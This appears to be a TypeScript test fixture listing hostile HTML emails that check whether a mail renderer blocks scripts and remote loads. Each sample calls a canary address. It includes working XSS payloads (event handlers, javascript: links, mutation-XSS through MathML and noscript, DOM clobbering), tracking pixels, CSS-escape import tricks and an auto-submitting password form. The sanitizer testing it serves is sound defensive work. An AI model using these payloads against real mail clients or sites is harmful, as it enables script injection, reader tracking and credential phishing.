/** One message that tries to run something, to ask for something or to leave its place. */
export type HostileMail = { name: string; html: string };

/**
 * Every way of a message to make a request that we know of. `canary` is the address all of them
 * ask for, such as `https://canary.example`: a server there that hears nothing proves the reader.
 * The unit tests and the check screen of the phone app share these.
 */
export function hostileMail(canary: string): HostileMail[] {
  const at = (path: string) => `${canary}/${path}`;
  const scheme = canary.slice(0, canary.indexOf("://"));
  /** The same address with its scheme written in CSS escapes, which a pattern does not see. */
  const escaped = (path: string) => [...scheme].map((letter) => `\\${letter.charCodeAt(0).toString(16)} `).join("") + at(path).slice(scheme.length);
  const mail = (name: string, html: string): HostileMail => ({ name, html });
  return [
    // Scripts
    mail("script element", `<p>Hello</p><script>new Image().src="${at("script")}"</script>`),
    mail("remote script", `<script src="${at("remote.js")}"></script><p>Hello</p>`),
    mail("event handlers", `<body onload="fetch('${at("onload")}')"><img src="x" onerror="fetch('${at("onerror")}')"><p onclick="fetch('${at("onclick")}')" onpointerover="fetch('${at("over")}')">Hello</p></body>`),
    mail("script links", `<a href="javascript:fetch('${at("js")}')">One</a><a href=" jav&#x09;ascript:fetch('${at("tab")}')">Two</a><a href="vbscript:x">Three</a>`),
    mail("script in SVG", `<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('${at("svg")}')"><script>fetch('${at("svgscript")}')</script><a xlink:href="javascript:alert(1)"><text y="20">Tap</text></a><animate attributeName="href" values="javascript:alert(1)"/></svg>`),
    mail("mutation of MathML", `<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=${at("mxss")} onerror=fetch('${at("mxss2")}')&gt;"></table></mtext></math>`),
    mail("mutation of a template", `<form><math><mtext></form><form><mglyph><svg><mtext><style><path id="</style><img onerror=fetch('${at("path")}') src=${at("path.png")}>"></form>`),
    mail("noscript", `<noscript><p title="</noscript><img src=${at("noscript")} onerror=alert(1)>"></noscript>`),
    mail("names of the document", `<img name="querySelectorAll" src="${at("clobber")}"><form id="documentElement"><input name="ownerDocument"></form><a id="body"></a>`),

    // Pictures and trackers
    mail("tracking pixel", `<p>Hello</p><img src="${at("open?id=1")}" width="1" height="1"><img src="${at("pixel.gif")}" style="display:none">`),
    mail("responsive pictures", `<img srcset="${at("1x.png")} 1x, ${at("2x.png")} 2x"><picture><source srcset="${at("source.webp")}"><img src="${at("fallback.png")}"></picture>`),
    mail("old picture attributes", `<body background="${at("body.png")}"><table background="${at("table.png")}"><tr><td background="${at("cell.png")}">Cell</td></tr></table><img lowsrc="${at("lowsrc")}" dynsrc="${at("dynsrc")}" longdesc="${at("longdesc")}"><input type="image" src="${at("input.png")}"></body>`),
    mail("address without a scheme", `<img src="${at("relative").slice(scheme.length + 1)}"><img src="/relative.png">`),
    mail("addresses in odd spellings", `<img src="${at("tab").replace(":", ":&#9;")}"><img src="${at("slash").replace("//", "\\\\")}"><img src="&#1;${at("control")}"><img src="${at("single").replace("//", "/")}"><p style='background:url("${at("a)b.png")}")'>Hello</p>`),
    mail("pictures in SVG", `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><image href="${at("image")}" width="9" height="9"/><image xlink:href="${at("xlink")}" width="9" height="9"/><use href="${at("use.svg#a")}"/><filter id="f"><feImage href="${at("fe")}"/></filter><rect width="9" height="9" filter="url(${at("filter.svg#f")})" fill="url(${at("fill.svg#f")})"/></svg>`),
    mail("sound and film", `<video autoplay poster="${at("poster")}" src="${at("video")}"><source src="${at("videosource")}"><track default src="${at("track.vtt")}"></video><audio autoplay src="${at("audio")}"></audio><bgsound src="${at("bgsound")}">`),

    // Styles
    mail("pictures in styles", `<style>p{background:url(${at("style")})} ul{list-style:url("${at("list")}")} a::before{content:url('${at("content")}')} @font-face{font-family:x;src:url(${at("font")})} b{font-family:x}</style><p style="background-image:url(${at("inline")});cursor:url(${at("cursor")}),auto">Hello <b>bold</b> <a href="#">link</a></p><ul><li>One</li></ul>`),
    mail("imported styles", `<style>@import "${at("import1")}";</style><style>@import url("${at("import2")}");</style><style>@import url(${at("import3")}) screen;</style><p>Hello</p>`),
    mail("styles in escapes", `<style>@\\69mport "${at("escape1")}";</style><style>@import "${escaped("escape2")}"; p{background:\\75rl(${at("escape3")})} div{background:url(${escaped("escape4")})}</style><p>Hello</p><div style="background:u\\72l(${at("escape5")})">There</div>`),
    mail("image sets", `<style>p{background-image:image-set("${at("set1")}" 1x)} div{background-image:-webkit-image-set(url(${at("set2")}) 1x)} :root{--later:url(${at("variable")})} b{background:var(--later)}</style><p>Hello</p><div>There</div><b>you</b>`),
    mail("linked styles", `<link rel="stylesheet" href="${at("css")}"><link rel="preload" as="image" href="${at("preload")}"><link rel="prefetch" href="${at("prefetch")}"><link rel="dns-prefetch" href="${canary}"><link rel="icon" href="${at("icon")}"><p>Hello</p>`),

    // Other documents and ways out
    mail("frames", `<iframe src="${at("iframe")}"></iframe><iframe srcdoc="<img src='${at("srcdoc")}'>"></iframe><object data="${at("object")}"></object><embed src="${at("embed")}"><portal src="${at("portal")}"></portal>`),
    mail("frameset", `<frameset cols="50%,50%"><frame src="${at("frame")}"></frameset>`),
    mail("redirect", `<meta http-equiv="refresh" content="0;url=${at("refresh")}"><base href="${canary}/"><p>Hello</p><img src="based.png">`),
    mail("form", `<form action="${at("form")}" method="post"><input name="password" autofocus onfocus="this.form.submit()"><button formaction="${at("button")}">Sign in</button></form>`),
    mail("links that report", `<a href="https://example.com" ping="${at("ping")}">A link</a><map name="m"><area shape="default" href="${at("area")}" ping="${at("areaping")}"></map>`),
    mail("its own policy", `<meta http-equiv="Content-Security-Policy" content="default-src *"><img src="${at("policy")}">`),
    mail("its own dark class and style slot", `<html class="dark"><head><style data-maho-theme-style="1"></style></head><body><img src="${at("slot")}"></body></html>`),

    mail("markup in the root tag", `<html title=">" data-a="class=" data-b="><style>@import url(${at("root1")})</style>" class="x"><head><style>p{background:url(${at("root2")})}</style></head><body><p>Hello</p></body></html>`),

    // Shape
    mail("as tall as the screen", `<body style="min-height:100vh;height:100%"><div style="min-height:100vh;padding:40px"><p style="height:calc(100dvh - 10px)">Tall</p></div></body>`),
    mail("very deep", `${"<div>".repeat(3000)}<img src="${at("deep")}">Deep`),
    mail("broken", `<table><tr><td>One<td>Two<img src=${at("broken1")} <b>Bold</table></p></div><!-- <img src="${at("comment")}"> --!><img src='${at("broken2")}'`),
  ];
}
